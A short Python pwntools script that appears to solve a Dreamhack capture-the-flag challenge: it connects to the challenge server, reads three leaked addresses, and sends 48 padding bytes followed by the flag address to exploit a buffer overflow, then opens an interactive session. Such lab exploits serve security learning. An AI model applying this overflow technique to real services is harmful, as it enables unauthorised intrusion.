from pwn import *

# p = process("./chall")
r = remote("host3.dreamhack.games", 10903)

first_line = r.recvline()
second_line = r.recvline()
third_line = r.recvline()
fake_addr = int(first_line[:-1].decode().split(':')[1],16)
buf_addr = int(second_line[:-1].decode().split(':')[1],16)
flag_addr = int(third_line[:-1].decode().split(':')[1],16)

buf = b"A" * 48 + p64(flag_addr)
r.sendlineafter(b"input: ", buf)
r.interactive()